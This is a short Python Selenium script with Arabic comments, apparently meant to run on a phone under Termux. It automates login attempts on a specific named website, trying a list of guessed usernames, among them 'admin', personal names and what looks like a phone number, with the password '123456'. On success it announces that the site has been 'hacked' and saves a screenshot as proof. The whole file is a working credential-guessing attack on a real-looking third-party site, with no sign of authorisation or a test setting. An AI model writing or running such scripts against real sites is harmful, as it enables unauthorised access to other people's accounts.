import time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service

# إعداد المتصفح
options = Options()
options.add_argument('--headless')
options.add_argument('--no-sandbox')
options.add_argument('--disable-dev-shm-usage')
options.add_argument('--disable-gpu')

# تحديد مسار السائق (chromedriver) في ترمكس
service = Service('/data/data/com.termux/files/usr/bin/chromedriver')

try:
    driver = webdriver.Chrome(service=service, options=options)
except Exception as e:
    print("خطأ في تشغيل المتصفح:", e)
    exit()

site = "https://mohamed-saad-elmomaiz.com"
driver.get(f"{site}/login.php")
time.sleep(2)

# نجرب تسجيل الدخول
usernames = ["admin", "yassin", "01224661244", "mohamed"]
password = "123456"

for user in usernames:
    print(f"جاري تجربة: {user} / {password}")
    try:
        user_field = driver.find_element(By.NAME, "username")
        pass_field = driver.find_element(By.NAME, "password")
        
        user_field.clear()
        pass_field.clear()
        user_field.send_keys(user)
        pass_field.send_keys(password)
        
        # إرسال الفورم
        driver.find_element(By.TAG_NAME, "form").submit()
        time.sleep(3)
        
        # فحص إذا دخلنا (يعني ما رجعنا لصفحة الدخول)
        if "login" not in driver.current_url:
            print(f"\n[!!!] تم الاختراق! {user} / {password}")
            print(f"الرابط الحالي: {driver.current_url}")
            # نأخذ صورة للشاشة كدليل
            driver.save_screenshot("hacked_proof.png")
            print("تم حفظ صورة الشاشة: hacked_proof.png")
            break
        else:
            print("فشل.")
            driver.get(f"{site}/login.php")
            time.sleep(1)
    except Exception as e:
        print("خطأ أثناء المحاولة:", e)

driver.quit()
